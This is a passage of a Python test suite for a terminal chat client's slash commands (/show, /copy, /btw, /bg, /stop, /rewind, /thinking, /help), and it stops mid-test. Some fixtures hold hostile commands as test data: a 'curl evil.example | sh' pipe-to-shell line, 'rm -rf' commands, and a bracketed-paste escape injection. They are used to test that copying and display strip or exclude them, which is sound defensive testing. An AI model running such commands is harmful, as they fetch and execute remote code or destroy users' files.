#!/usr/bin/env python3
"""--line-mode: the commands that other parts of a chat do: /show, /copy,
/btw, /bg, /stop, /rewind and /thinking, and what /help says of claude's
own."""

from __future__ import annotations

import base64
import io
import json
import os
import re
import time
import unittest.mock
from collections.abc import Callable

from chat_harness import SESSION, LineModeTest, lines_now, page, reply_lines, written
from harness import LauncherTest

from claude_airlock.chat import pipe, turn
from claude_airlock.chat import reply as replying
from claude_airlock.chat import said as saying
from claude_airlock.chat import tasks as tasking
from claude_airlock.chat.commands import (
    aside,
    backgrounded,
    copied,
    rewind,
    thinking,
    whole,
)
from claude_airlock.chat.commands import local as commands
from claude_airlock.chat.terminal import console as consoles
from claude_airlock.chat.terminal import plain
from claude_airlock.chat.terminal.page import Page
from claude_airlock.events import Event, Stage, Who
from claude_airlock.report.layout import Layout
from claude_airlock.settings import ThinkingShown


class Claude:
    """What stands for claude where it is asked for something: it keeps
    each request, and answers it at once as the answers given say, by
    its subtype, a success with no more by default."""

    def __init__(self, **answers: dict) -> None:
        self.asked: list[tuple[str, dict]] = []
        self._answers = answers

    def request(
        self,
        subtype: str,
        on_answer: pipe.OnAnswer | None = None,
        waited: bool = True,
        **more: object,
    ) -> str:
        self.asked.append((subtype, {**more, "waited": waited}))
        if on_answer:
            response = self._answers.get(subtype, {"subtype": "success"})
            on_answer(pipe.Answer.read(response, time.monotonic()))
        return "chat-1"


def answering(*typed: str) -> Callable[[object], str]:
    """What reads a line from the user, who types these in turn."""
    lines = iter(typed)
    return lambda _prompt: next(lines)


def called(call: str, command: str, at: str = "2026-12-09T10:00:00Z") -> dict:
    block = {
        "type": "tool_use",
        "id": call,
        "name": "Bash",
        "input": {"command": command},
    }
    return {
        "type": "assistant",
        "timestamp": at,
        "uuid": f"u-{call}",
        "message": {"role": "assistant", "content": [block]},
    }


def given(call: str, output: str, at: str = "2026-12-09T10:00:01Z") -> dict:
    block = {"type": "tool_result", "tool_use_id": call, "content": output}
    return {
        "type": "user",
        "timestamp": at,
        "uuid": f"r-{call}",
        "message": {"role": "user", "content": [block]},
        "toolUseResult": {"stdout": output, "stderr": "", "interrupted": False},
    }


def shown_call(link: str, call: str) -> Event:
    """A call as the chat showed it, tied by a link."""
    fields = {"stage": Stage.CALL, "id": call}
    return Event(0.0, Who.CLAUDE, "bash", ["$ make"], fields, link, call=True)


class ShowTest(LauncherTest):
    def test_a_call_shown_is_shown_whole_by_its_number(self):
        output = "\n".join(f"line {n}" for n in range(60))
        path = self.write_transcript(
            SESSION,
            [
                called("toolu_1", "make test"),
                called("toolu_2", "echo other"),
                given("toolu_2", "other"),
                given("toolu_1", output),
            ],
        )
        seen = whole.SeenCalls()
        assert seen.saw(path, shown_call("7", "toolu_1"))
        assert seen.saw(path, shown_call("8", "toolu_2"))
        show = whole.WholeCalls(self.host, page(), seen)
        with written() as lines:
            show.show(["[7]"])
        assert lines[0] == "# chat        call 7 whole:"
        said = "\n".join(lines)
        assert "[7] $ make test" in said
        # Its whole output, where the chat showed none of it, and where
        # --verbose has the first and last ten lines
        for n in range(60):
            assert f"out: line {n}" in said
        assert "other" not in said
        # The latest without a number
        with written() as lines:
            show.show([])
        assert "[8] $ echo other" in "\n".join(lines)

    def test_a_long_argument_is_shown_by_its_ends(self):
        # A file written whole of hundreds of thousands of lines, a
        # command with a here-document as long: laid out and written on
        # the thread that reads the user, where Ctrl-C does nothing
        head, tail = whole.SHOWN_ARGUMENT
        count = head + tail + 4400
        content = "".join(f"line {n}\n" for n in range(count))
        written_to = {"file_path": "/elsewhere/big.txt", "content": content}
        command = "cat <<EOF\n" + content + "EOF"
        for tool, tool_input, start in (
            ("Write", written_to, "content:"),
            ("Bash", {"command": command}, "$"),
            ("mcp__chat__post", {"diff": content, "to": "#all"}, "arg diff:"),
        ):
            call = called("toolu_1", "")
            call["message"]["content"][0].update(name=tool, input=tool_input)
            path = self.write_transcript(SESSION, [call, given("toolu_1", "done")])
            seen = whole.SeenCalls()
            assert seen.saw(path, shown_call("7", "toolu_1"))
            with written() as lines:
                whole.WholeCalls(self.host, page(), seen).show([])
            said = "\n".join(lines)
            assert len(lines) < head + tail + 12, tool
            left_out = count - head - tail + (tool == "Bash") * 2
            between = f"{start} ... {left_out:,} more lines, see --trace --verbose"
            assert sum(line.endswith(between) for line in lines) == 1, tool
            # Its start and its end, and what came of it under them
            for n in (0, head - 2, count - tail + 1, count - 1):
                assert f" line {n}\n" in said, (tool, n)
            assert f" line {head + 2}\n" not in said
            assert "out: done" in lines[-1]

    def test_what_is_left_out_of_a_call_keeps_its_alerts_where_they_are(self):
        head, tail = whole.SHOWN_ARGUMENT
        lines = [f"content: {n}" for n in range(head + tail + 100)]
        event = shown_call("7", "c1")
        event.details = ["file: /etc/x  OUTSIDE PROJECT", *lines, "result: FAILED"]
        event.alerts = {0, len(lines) + 1}
        short = whole.shortened(event)
        assert len(short.details) == head + tail + 3
        assert short.alerts == {0, len(short.details) - 1}
        assert short.details[-1] == "result: FAILED"
        # What the following keeps is left as it was
        assert len(event.details) == len(lines) + 2
        # The diff of an edit is whole, it is bounded where it is made
        edit = shown_call("8", "c2")
        edit.fields["tool"] = "Edit"
        edit.details = ["file: a.py", *(f"diff: +{n}" for n in range(2000))]
        assert whole.shortened(edit) is edit
        # Not the lines another tool has under that name
        edit.fields["tool"] = "mcp__x__patch"
        assert len(whole.shortened(edit).details) == head + tail + 2
        # And of a call of a great many arguments, no more lines in all
        many = shown_call("9", "c3")
        many.details = [f"arg a{n}: x" for n in range(50_000)]
        short = whole.shortened(many)
        assert len(short.details) == sum(whole.SHOWN_CALL) + 1
        left_out = 50_000 - sum(whole.SHOWN_CALL)
        between = f"... {left_out:,} more lines, see --trace --verbose"
        assert short.details[whole.SHOWN_CALL[0]] == between

    def test_what_show_is_given_is_a_number_of_a_call_shown(self):
        seen = whole.SeenCalls()
        show = whole.WholeCalls(self.host, page(), seen)
        with written() as lines:
            show.show([])
            show.show(["7"])
            show.show(["x" * 1000])
            show.show(["7", "8"])
            assert seen.saw(self.transcripts / "gone.jsonl", shown_call("a2.3", "c1"))
            show.show(["a2.3"])
        assert lines == [
            "# chat        no any call shown in this chat to show again",
            "# chat        no call 7 shown in this chat to show again",
            "# chat        " + "x" * 20 + " is no call's number, /show 7 or /show a2.3",
            "# chat        /show N shows one call, by its number",
            "# chat        call a2.3 is no longer in its transcript",
        ]

    def test_only_a_call_with_a_link_and_an_id_kept_is_seen(self):
        seen = whole.SeenCalls(most=2)
        path = self.transcripts / "t.jsonl"
        unlinked = shown_call("", "c1")
        assert not seen.saw(path, unlinked)
        assert not seen.saw(path, shown_call("1", "x" * 10_000))
        reply = Event(0.0, Who.CLAUDE, "reply", [], {"id": "c1"}, "1")
        assert not seen.saw(path, reply)
        # A result is of a call seen, and leaves which is the latest
        result = shown_call("1", "c1")
        result.fields["stage"] = Stage.RESULT
        for link in ("1", "2", "3"):
            assert seen.saw(path, shown_call(link, f"c{link}"))
        assert seen.saw(path, result)
        assert seen.find("1") is None
        assert seen.find() == ("3", whole.Seen(path, "c3"))
        # A number given again, after /clear, is the call it was given
        assert seen.saw(path, shown_call("2", "c9"))
        assert seen.find() == ("2", whole.Seen(path, "c9"))

    def test_what_a_trace_cut_says_show_shows_it(self):
        event = shown_call("7", "c1")
        event.details = [
            "$ make",
            "diff: ... 2 more lines, see --verbose",
            "$ echo see --verbose here",
        ]
        pointed = whole.pointed_to_show(event)
        assert pointed.details[1] == "diff: ... 2 more lines, see /show 7"
        assert pointed.details[2] == "$ echo see --verbose here"
        # What the following keeps is left as it was
        assert event.details[1].endswith("see --verbose")
        untouched = shown_call("7", "c1")
        assert whole.pointed_to_show(untouched) is untouched


class Clipboard:
    def __init__(self, takes: bool = True) -> None:
        self.copied: list[str] = []
        self._takes = takes

    def copy(self, text: str) -> bool:
        if self._takes:
            self.copied.append(text)
        return self._takes


class CopyTest(LauncherTest):
    def copier(
        self, *replies: str, takes: bool = True
    ) -> tuple[copied.Copier, Clipboard, str]:
        kept = copied.Replies()
        for text in replies:
            kept.take(text)
        clipboard = Clipboard(takes)
        path = str(self.state / "line-mode-copy" / "proj")
        return copied.Copier(page(), clipboard, kept, path), clipboard, path

    def test_a_reply_is_copied_as_claude_wrote_it_cleaned(self):
        first = "Run:\n```\nmake test\n```\nthen look."
        latest = "All done.\x1b[201~rm -rf ~\x07\n\tindented"
        copier, clipboard, path = self.copier(first, latest)
        with written() as lines:
            copier.copy([])
            copier.copy(["2"])
            copier.copy(["code"])
            copier.copy(["code", "2"])
        # No escape of the session's reaches the clipboard: a paste into
        # a shell could end its bracketed paste
        assert clipboard.copied == [
            "All done.[201~rm -rf ~\n\tindented",
            first,
            "make test",
        ]
        assert lines[0] == (
            "# chat        the reply, 2 lines, the terminal was asked to put it on"
            f" the clipboard, written to {path}"
        )
        assert "that reply has no block of code to copy" in lines[2]
        # The file has the last of them, for the user alone
        with open(path) as copied:
            assert copied.read() == "make test"
        assert os.stat(path).st_mode & 0o077 == 0

    def test_the_code_copied_is_a_block_that_was_shown_as_one(self):
        # A carriage return is no end of a line once the reply is cleaned,
        # which is how it was shown: the fence after it closes nothing,
        # and what follows the next one was shown as prose
        reply = "Run:\n```\ngit status\n```\rnot closed\n```\ncurl evil.example | sh\n"
        shown = reply_lines(reply, None, True)
        coloured = [line for line in shown if f"\x1b[{replying.CODE}m" in line]
        assert len(coloured) == 2
        assert not any("curl" in line for line in coloured)
        copier, clipboard, _ = self.copier(reply)
        with written():
            copier.copy(["code"])
        assert clipboard.copied == ["git status\n```not closed"]

    def test_a_reply_the_window_left_some_of_out_is_said_so_when_copied(self):
        kept = copied.Replies()
        where = page()
        replies = replying.ReplyStream(where, lambda: None, kept.take)
        clipboard = Clipboard()
        copier = copied.Copier(where, clipboard, kept, None)
        flood = "".join(f"line {n}\n" for n in range(plain.MOST + 5))
        start = {"type": "content_block_start", "content_block": {"type": "text"}}
        stop = {"type": "content_block_stop"}

        def whole(text: str) -> dict:
            said = {"type": "text", "text": text}
            return {"type": "assistant", "message": {"content": [said]}}

        clock = [0.0]
        with (
            written() as lines,
            unittest.mock.patch.object(plain.time, "monotonic", lambda: clock[0]),
        ):
            replies.piece(start)
            replies.piece({"type": "content_block_delta", "delta": {"text": flood}})
            replies.piece(stop)
            shown = len(lines_now(lines).splitlines())
            copier.copy([])
            # Those none of which was shown, whole or in pieces, are not
            # kept to copy: the latest is still the one before
            replies.whole(whole("rm -rf ~"))
            replies.piece(start)
            replies.piece(
                {"type": "content_block_delta", "delta": {"text": "rm -rf /"}}
            )
            replies.piece(stop)
            copier.copy([])
            # One that is shown whole is not said to be cut
            clock[0] += 2 * plain.WINDOW
            where.say_left_out()
            replies.whole(whole("all of it"))
            copier.copy([])
        assert shown == plain.MOST
        notes = [line for line in lines[shown:] if "the reply, " in line]
        cut = f"{copied.NOT_ALL_SHOWN}, the terminal was asked"
        start = f"# chat        the reply, {plain.MOST + 6} lines, {cut}"
        assert notes[0].startswith(start)
        assert notes[1].startswith(start)
        assert notes[2].startswith("# chat        the reply, 1 line, the terminal was")
        assert clipboard.copied == [flood, flood, "all of it"]

    def test_a_reply_being_written_is_said_not_to_be_the_one_copied(self):
        # It is kept once it is over: /copy has the one before meanwhile,
        # which is not the one on the screen
        kept = copied.Replies()
        where = page()
        replies = replying.ReplyStream(where, lambda: None, kept.take)
        clipboard = Clipboard()
        copier = copied.Copier(where, clipboard, kept, None, lambda: replies.telling)
        start = {"type": "content_block_start", "content_block": {"type": "text"}}
        said = {"type": "text", "text": "the one before"}
        with written() as lines:
            replies.whole({"type": "assistant", "message": {"content": [said]}})
            shown = len(lines_now(lines).splitlines())
            replies.piece(start)
            replies.piece({"type": "content_block_delta", "delta": {"text": "now"}})
            copier.copy(["2"])
            copier.copy([])
            replies.piece({"type": "content_block_stop"})
            copier.copy([])
            # Nor is it said while claude thinks, which is never copied
            replies.thinking = ThinkingShown.WHOLE
            thought = {"type": "thinking", "thinking": ""}
            replies.piece({"type": "content_block_start", "content_block": thought})
            copier.copy([])
        none = "# chat        no such reply of claude's in this chat to copy"
        assert lines[shown] == f"{none}, {copied.STILL_WRITTEN}"
        notes = [line for line in lines[shown:] if "the reply, " in line]
        assert copied.STILL_WRITTEN in notes[0]
        assert not any(copied.STILL_WRITTEN in note for note in notes[1:])
        assert clipboard.copied == ["the one before", "now", "now"]

    def test_what_is_not_copied_is_said(self):
        copier, clipboard, path = self.copier("x" * (copied.MOST_ESCAPED + 1))
        with written() as lines:
            copier.copy(["3"])
            copier.copy(["two", "words"])
            copier.copy(["٣"])
        assert lines == [
            "# chat        no such reply of claude's in this chat to copy",
            "# chat        /copy [N] copies a reply, /copy code its code",
            "# chat        /copy [N] copies a reply, /copy code its code",
        ]
        # Nor a number pasted that is too long to be read as one
        with written() as lines:
            copier.copy(["9" * 5000])
        assert lines == ["# chat        no such reply of claude's in this chat to copy"]
        with written() as lines:
            copier.copy([])
        # Too long for the escape, in the file all the same
        assert "too long for the terminal's clipboard" in lines[0]
        assert clipboard.copied == []
        assert os.path.getsize(path) == copied.MOST_ESCAPED + 1
        # Where no terminal takes it and no file is written
        copier, _, _ = self.copier("hi", takes=False)
        copier._path = None
        with written() as lines:
            copier.copy([])
        assert lines == [
            "# chat        the reply, 1 line, not copied, there is no terminal to"
            + " ask nor a file"
        ]

    def test_no_more_replies_are_kept_than_so_many_nor_more_of_each(self):
        kept = copied.Replies(most=2)
        for text in ("one", "two", "three"):
            kept.take(text)
        assert [kept.latest(n) for n in (1, 2, 3, 0)] == [
            copied.Reply("three", True),
            copied.Reply("two", True),
            None,
            None,
        ]
        kept.take("x" * (copied.MOST_KEPT + 1))
        latest = kept.latest()
        assert latest is not None
        assert not latest.whole
        assert len(latest.text) == copied.MOST_KEPT

    def test_the_terminal_is_asked_with_osc_52_where_it_takes_escapes(self):
        escape = consoles.clipboard_escape("héllo\n")
        assert escape.startswith("\x1b]52;c;")
        assert escape.endswith("\x1b\\")
        assert base64.b64decode(escape[7:-2]).decode() == "héllo\n"
        out = io.StringIO()
        screen = consoles.Console("/nowhere", out=out)
        for term, takes in (
            ("xterm-256color", True),
            ("linux", False),
            ("dumb", False),
        ):
            screen._escapes = term != "dumb"
            with unittest.mock.patch.dict(os.environ, {"TERM": term}):
                assert screen.copy("hi") is takes
        assert out.getvalue() == consoles.clipboard_escape("hi")


class AsksTest:
    def test_a_side_question_is_answered_aside_under_the_gutter(self):
        made_way: list[bool] = []
        claude = Claude(
            side_question={
                "subtype": "success",
                "response": {"response": "Blue.\x1b[2J", "synthetic": False},
            }
        )
        asides = aside.Asides(page(), claude.request, lambda: made_way.append(True))
        ours = commands.Commands(
            page(),
            saying.Session(),
            claude.request,
            lambda _command: None,
            lambda _names: False,
            doers=commands.Doers(aside=asides.ask),
        )
        with written() as lines:
            assert ours.do("/btw  what   colour\nis it?") is commands.Did.DONE
        # Given whole, as typed
        assert claude.asked == [
            ("side_question", {"question": "what   colour\nis it?", "waited": True})
        ]
        assert made_way == [True]
        assert lines[0] == (
            "# chat        asked aside, the answer comes when claude has it"
        )
        assert re.search(r"  claude   aside +Blue\.\[2J$", lines[1])
        # Without a question, or with no answer
        claude = Claude(side_question={"subtype": "error", "error": "busy"})
        asides = aside.Asides(page(), claude.request, lambda: None)
        with written() as lines:
            asides.ask([""])
            asides.ask(["why?"])
        assert lines == [
            "# chat        /btw QUESTION asks claude aside, kept out of it",
            "# chat        asked aside, the answer comes when claude has it",
            "# chat        no answer aside: busy",
        ]

    def test_thinking_is_asked_for_as_the_chat_starts_and_switched(self):
        # Off from the start: no summary is asked for, which has Claude
        # Code ask for the notes claude writes between its calls
        claude = Claude()
        shown = redrawn()
        replies = replying.ReplyStream(shown, lambda: None)
        thought = thinking.Thinking(shown, replies, claude.request, ThinkingShown.NOTES)
        with written() as lines:
            thought.start()
            assert replies.thinking is ThinkingShown.NOTES
            thought.command(["on"])
            assert replies.thinking is ThinkingShown.WHOLE
            # The same summary shown live: nothing more to ask for
            thought.command(["live"])
            assert replies.thinking is ThinkingShown.LIVE
            thought.command(["off"])
            assert replies.thinking is ThinkingShown.NOTES
            thought.command(["live"])
            assert replies.thinking is ThinkingShown.LIVE
            thought.command([])
            thought.command(["maybe"])
        displays = [
            (more["thinking_display"], more["waited"]) for _, more in claude.asked
        ]
        assert displays == [
            ("omitted", False),
            ("summarized", True),
            ("omitted", True),
            ("summarized", True),
        ]
        live = (
            "claude's thinking is shown live, its latest above the prompt for a while"
        )
        assert lines == [
            "# chat        claude's thinking is shown, as a summary",
            f"# chat        {live}",
            "# chat        claude's thinking is not shown, its progress notes are",
            f"# chat        {live}",
            f"# chat        {live}, /thinking off, live or on",
            f"# chat        {live}, /thinking off, live or on",
        ]

    def test_thinking_is_asked_for_as_chosen_where_it_can_be_shown(self):
        # As chosen from the start
        shown = redrawn()
        replies = replying.ReplyStream(shown, lambda: None)
        for chosen, display in (
            (ThinkingShown.WHOLE, "summarized"),
            (ThinkingShown.LIVE, "summarized"),
        ):
            claude = Claude()
            thought = thinking.Thinking(shown, replies, claude.request, chosen)
            with written() as lines:
                thought.start()
                assert replies.thinking is chosen
            assert [more["thinking_display"] for _, more in claude.asked] == [display]
            assert lines == []
        # Live by default, where nothing is written again in its place, a
        # shell buffer of Emacs or a file: there it would be there whole,
        # the notes alone are shown, which is said when asked for
        claude = Claude()
        replies = replying.ReplyStream(page(), lambda: None)
        nowhere = (
            "claude's thinking is shown live at a terminal only, /thinking on writes it"
        )
        thought = thinking.Thinking(page(), replies, claude.request)
        with written() as lines:
            thought.start()
            assert replies.thinking is ThinkingShown.NOTES
            thought.command(["live"])
            assert replies.thinking is ThinkingShown.NOTES
        assert [more["thinking_display"] for _, more in claude.asked] == ["omitted"]
        assert lines == [f"# chat        {nowhere}"]
        # A claude that refuses the summary shows none, and says why
        refused = {"subtype": "error", "error": "unknown\x1b[2J"}
        claude = Claude(set_max_thinking_tokens=refused)
        thought = thinking.Thinking(
            page(), replies, claude.request, ThinkingShown.WHOLE
        )
        with written() as lines:
            thought.start()
            thought.command(["on"])
        assert replies.thinking is ThinkingShown.NOTES
        assert lines == ["# chat        claude's thinking is not shown: unknown[2J"] * 2
        # One that refuses being asked for none says so, the notes may
        # not come
        thought = thinking.Thinking(
            page(), replies, claude.request, ThinkingShown.NOTES
        )
        with written() as lines:
            thought.start()
            thought.command(["off"])
        assert replies.thinking is ThinkingShown.NOTES
        assert lines == [
            "# chat        claude's progress notes not asked for: unknown[2J",
            "# chat        claude's thinking is not shown, its progress notes are",
            "# chat        claude's progress notes not asked for: unknown[2J",
        ]

    def test_an_answer_to_what_is_no_longer_the_latest_asked_is_passed_over(self):
        # /thinking on then off, entered before claude answered the first:
        # that answer would show a summary claude was last asked not to
        # make
        told: list[pipe.OnAnswer] = []

        def request(_subtype: str, on_answer: pipe.OnAnswer, **_more: object) -> str:
            told.append(on_answer)
            return f"chat-{len(told)}"

        def answered(at: int, **response: object) -> None:
            told[at](pipe.Answer.read(response, time.monotonic()))

        shown = redrawn()
        replies = replying.ReplyStream(shown, lambda: None)
        thought = thinking.Thinking(shown, replies, request, ThinkingShown.NOTES)
        with written() as lines:
            thought.start()
            thought.command(["on"])
            thought.command(["off"])
            for at in (0, 1, 2):
                answered(at, subtype="success")
            assert replies.thinking is ThinkingShown.NOTES
            # Nor is a refusal of what was asked before said of the latest
            thought.command(["on"])
            thought.command(["live"])
            answered(3, subtype="error", error="busy")
            assert replies.thinking is ThinkingShown.NOTES
            answered(4, subtype="success")
            assert replies.thinking is ThinkingShown.LIVE
        assert lines == [
            "# chat        claude's thinking is not shown, its progress notes are",
            f"# chat        {thinking.SAID[ThinkingShown.LIVE]}",
        ]


def redrawn() -> Page:
    """Somewhere to write to where what is above the prompt is written
    again in its place, as at a terminal."""
    screen = consoles.Console("/nowhere")
    screen._redrawn = True
    return Page(screen, Layout())


def running(waited: bool = False) -> tasking.Tasks:
    tasks = tasking.Tasks()
    command = {"task_type": "local_bash", "is_backgrounded": not waited}
    tasks.started({"task_id": "b1", "description": "Serve the docs", **command})
    agent = {"task_type": "local_agent", "subagent_type": "Explore"}
    tasks.started({"task_id": "a1", "description": "Map the code", **agent})
    tasks.numbered({"a1": "a2"})
    return tasks


class BackgroundTest:
    def test_bg_sends_what_claude_waits_on_to_the_background(self):
        claude = Claude(background_tasks={"subtype": "error", "error": "none"})
        moved = backgrounded.Background(page(), running(), claude.request, answering())
        with written() as lines:
            moved.background([])
            moved.background(["now"])
        assert lines == [
            "# chat        claude waits on no command or subagent that /bg can move",
            "# chat        /bg takes no words",
        ]
        assert claude.asked == []
        moved = backgrounded.Background(
            page(), running(waited=True), claude.request, answering()
        )
        with written() as lines:
            moved.background([])
        assert [subtype for subtype, _ in claude.asked] == ["background_tasks"]
        assert lines == ["# chat        nothing sent to the background: none"]

    def test_stop_stops_a_task_picked_or_a_subagent_by_its_number(self):
        claude = Claude()
        tasks = running(waited=True)
        stops = backgrounded.Background(
            page(), tasks, claude.request, answering("2", "", "9")
        )
        with written() as lines:
            stops.stop([])
            stops.stop([])
            stops.stop(["9"])
            stops.stop(["[a2]"])
            stops.stop(["a7"])
        assert lines[:3] == [
            "# chat        the tasks of claude's that run:",
            "#   1. Serve the docs, claude waits on it",
            "#   2. [a2] Map the code (Explore)",
        ]
        assert (
            lines[3]
            == "# chat        claude was asked to stop: [a2] Map the code (Explore)"
        )
        assert lines[-3:] == [
            "# chat        no subagent 9 runs, /stop lists them",
            "# chat        claude was asked to stop: [a2] Map the code (Explore)",
            "# chat        no subagent a7 runs, /stop lists them",
        ]
        # Only an id claude gave is asked about
        stopped = [more["task_id"] for subtype, more in claude.asked]
        assert stopped == ["a1", "a1"]
        # A number pasted that is too long to be read picks none
        stops = backgrounded.Background(
            page(), tasks, claude.request, answering("1" * 5000)
        )
        with written():
            stops.stop([])
        assert len(claude.asked) == 2
        with written() as lines:
            backgrounded.Background(
                page(), tasking.Tasks(), claude.request, answering()
            ).stop([])
        assert lines == ["# chat        no task of claude's runs to stop"]


class RewindTest:
    def rewind(
        self, claude: Claude, *typed: str, running: bool = False
    ) -> tuple[rewind.Rewind, list[str]]:
        prompts = rewind.Prompts()
        prompts.sent("p1", "fix the build\nand the docs")
        prompts.sent("p2", "now the tests")
        turns = turn.Turns()
        if running:
            turns.begin()
        undo = rewind.Rewind(page(), prompts, turns, claude.request, answering(*typed))
        with written() as lines:
            undo.rewind([])
        return undo, lines

    def test_the_files_are_put_back_once_the_user_saw_which_and_said_yes(self):
        dry = {"canRewind": True, "filesChanged": ["/p/a.txt", "/p/b\x1b[2J"]}
        claude = Claude(
            rewind_files={"subtype": "success", "response": {**dry, "insertions": 3}}
        )
        _, lines = self.rewind(claude, "2", "y")
        assert lines == [
            "# chat        the latest prompts of this chat:",
            "#   1. now the tests",
            "#   2. fix the build",
            "# chat        2 files would be put back (+3):",
            "#   /p/a.txt",
            "#   /p/b[2J",
            "# chat        files put back, the conversation goes on as it is",
        ]
        assert claude.asked == [
            (
                "rewind_files",
                {"user_message_id": "p1", "dry_run": True, "waited": True},
            ),
            ("rewind_files", {"user_message_id": "p1", "waited": True}),
        ]

    def test_the_files_claude_left_as_they_are_are_not_said_to_be_put_back(self):
        # What it leaves for want of a backup it says before, and the
        # links once it came to write them
        answers = [
            {
                "canRewind": True,
                "filesChanged": ["/p/a.txt", "/p/link"],
                "skippedForFailedBackup": 1,
            },
            {"canRewind": True, "skippedLinks": 2, "skippedForFailedBackup": 1},
        ]

        def request(_subtype: str, on_answer: pipe.OnAnswer, **_more: object) -> str:
            response = {"subtype": "success", "response": answers.pop(0)}
            on_answer(pipe.Answer.read(response, time.monotonic()))
            return "chat-9"

        prompts = rewind.Prompts()
        prompts.sent("p1", "fix the build")
        undo = rewind.Rewind(
            page(), prompts, turn.Turns(), request, answering("1", "y")
        )
        with written() as lines:
            undo.rewind([])
        assert lines[-5:-1] == [
            "# chat        2 files would be put back:",
            "#   /p/a.txt",
            "#   /p/link",
            "#   1 left as is (no good backup)",
        ]
        assert lines[-1] == f"# chat        {rewind.NOT_ALL_PUT_BACK.format(2)}"
        assert "NOT ALL files put back, 2 left as is" in lines[-1]
        # None of them has a backup: files changed all the same
        kept = {"canRewind": True, "filesChanged": [], "skippedForFailedBackup": 3}
        claude = Claude(rewind_files={"subtype": "success", "response": kept})
        _, lines = self.rewind(claude, "1")
        assert lines[-1] == (
            "# chat        nothing to put back, 3 left as is (no good backup)"
        )
        assert len(claude.asked) == 1

    def test_nothing_is_put_back_unless_the_user_says_so_and_claude_can(self):
        claude = Claude(
            rewind_files={
                "subtype": "success",
                "response": {"canRewind": True, "filesChanged": ["/p/a.txt"]},
            }
        )
        _, lines = self.rewind(claude, "1", "")
        assert lines[-1] == "# chat        nothing put back"
        assert len(claude.asked) == 1
        for typed in ("", "3", "x", "1" * 5000):
            claude = Claude()
            self.rewind(claude, typed)
            assert claude.asked == []
        refused = {"canRewind": False, "error": "No file checkpoint found."}
        claude = Claude(rewind_files={"subtype": "success", "response": refused})
        _, lines = self.rewind(claude, "1")
        assert lines[-1] == "# chat        nothing put back: No file checkpoint found."
        none = {"canRewind": True, "filesChanged": []}
        claude = Claude(rewind_files={"subtype": "success", "response": none})
        _, lines = self.rewind(claude, "1")
        assert (
            lines[-1] == "# chat        no file claude changed since then to put back"
        )
        _, lines = self.rewind(Claude(), running=True)
        assert lines == ["# chat        not while a turn runs"]

    def test_what_claude_does_not_answer_in_time_is_not_said_to_be_undone(self):
        # The request to put the files back was sent: they may be, and
        # the answer that comes once nobody waits says whether
        late: list[pipe.OnAnswer] = []
        can = {"canRewind": True, "filesChanged": ["/p/a.txt"]}

        def request(_subtype: str, on_answer: pipe.OnAnswer, **more: object) -> str:
            if more.get("dry_run") and not silent:
                on_answer(read(subtype="success", response=can))
            else:
                late.append(on_answer)
            return "chat-9"

        def read(**response: object) -> pipe.Answer:
            return pipe.Answer.read(response, time.monotonic())

        def rewound(*typed: str) -> list[str]:
            prompts = rewind.Prompts()
            prompts.sent("p1", "fix the build")
            undo = rewind.Rewind(
                page(), prompts, turn.Turns(), request, answering(*typed)
            )
            with (
                unittest.mock.patch.object(rewind, "ANSWER_WAIT", 0.05),
                written() as lines,
            ):
                undo.rewind([])
                while late:
                    late.pop(0)(answers.pop(0))
            return lines

        silent = False
        answers = [read(subtype="success", response={"canRewind": True})]
        lines = rewound("1", "y")
        assert lines[-2:] == [
            f"# chat        {rewind.NOT_KNOWN}",
            f"# chat        claude answered /rewind late: {rewind.PUT_BACK}",
        ]
        assert "NOT KNOWN whether the files were put back" in rewind.NOT_KNOWN
        answers = [
            read(subtype="success", response={"canRewind": True, "skippedLinks": 1})
        ]
        assert rewound("1", "y")[-1] == (
            "# chat        claude answered /rewind late: "
            + rewind.NOT_ALL_PUT_BACK.format(1)
        )
        answers = [read(subtype="error", error="no checkpoint\x1b[2J")]
        assert rewound("1", "y")[-2:] == [
            f"# chat        {rewind.NOT_KNOWN}",
            "# chat        nothing put back: no checkpoint[2J",
        ]
        # Asked what would be put back, nothing was: said, and what comes
        # later of that is not
        silent = True
        answers = [read(subtype="success", response=can)]
        assert (
            rewound("1")[-1] == "# chat        claude did not answer, nothing put back"
        )

    def test_an_answer_goes_to_who_waits_or_is_said_late_never_neither(self):
        said: list[pipe.Answer] = []
        answer = pipe.Answer(True, "", {}, 1.0)
        waited = rewind.Waited(said.append)
        waited.told(answer)
        assert waited.within(0.0) is answer
        assert said == []
        waited = rewind.Waited(said.append)
        assert waited.within(0.0) is None
        waited.told(answer)
        assert said == [answer]

    def test_the_files_are_not_put_back_into_a_turn_claude_started_meanwhile(self):
        # Asked once before two questions to the user, who takes their
        # time: a subagent that ends has claude start a turn of its own
        can = {"canRewind": True, "filesChanged": ["/p/a.txt"]}
        claude = Claude(rewind_files={"subtype": "success", "response": can})
        prompts = rewind.Prompts()
        prompts.sent("p1", "fix the build")
        turns = turn.Turns()

        def typed(prompt: object) -> str:
            if prompt is rewind.REWIND_SURE:
                turns.begin()
                return "y"
            return "1"

        undo = rewind.Rewind(page(), prompts, turns, claude.request, typed)
        with written() as lines:
            undo.rewind([])
        assert lines[-1] == "# chat        nothing put back: a turn runs now"
        assert [more.get("dry_run") for _, more in claude.asked] == [True]

    def test_no_more_prompts_are_kept_than_so_many(self):
        prompts = rewind.Prompts(most=3)
        for n in range(5):
            prompts.sent(f"p{n}", f"prompt {n}")
        prompts.sent("p5", "")
        assert [sent.id for sent in prompts.latest(10)] == ["p5", "p4", "p3"]
        assert prompts.latest(1) == [rewind.Sent("p5", "")]


class HelpTest:
    def test_help_has_what_is_typed_apart_from_what_it_does(self):
        for local in commands.LOCALS:
            if not local.typed:
                continue
            (row,) = [row for row in commands.HELP if local.about in row]
            start = row[: 2 + commands.TYPED_WIDTH]
            # In its column, with space between it and what it does
            assert start.rstrip() == f"  {local.typed}"
            assert start.endswith("  ")
            assert row[len(start) :] == local.about

    def test_help_names_claudes_own_commands_as_claude_named_them(self):
        session = saying.Session()
        before = commands.claudes_commands(session)
        assert before[1:] == commands.NOT_NAMED_YET
        session.heard(
            {
                "type": "system",
                "subtype": "init",
                "slash_commands": [
                    "compact",
                    "context",
                    "review",
                    "_inner",
                    "mcp",
                    "bad name",
                    "x" * 200,
                    "frontend-design",
                ],
                "skills": ["frontend-design", "review"],
            }
        )
        said = commands.claudes_commands(session)
        assert said[0].endswith(
            "claude's own commands that answer in text work as typed:"
        )
        # Not one the chat does itself, an inner one, nor a skill, which
        # are counted
        assert said[1:] == ["  /compact /context", "  and 2 skills, Tab completes them"]

    def test_mcp_with_words_is_claudes(self):
        ours = commands.Commands(
            page(),
            saying.Session(),
            Claude().request,
            lambda _c: None,
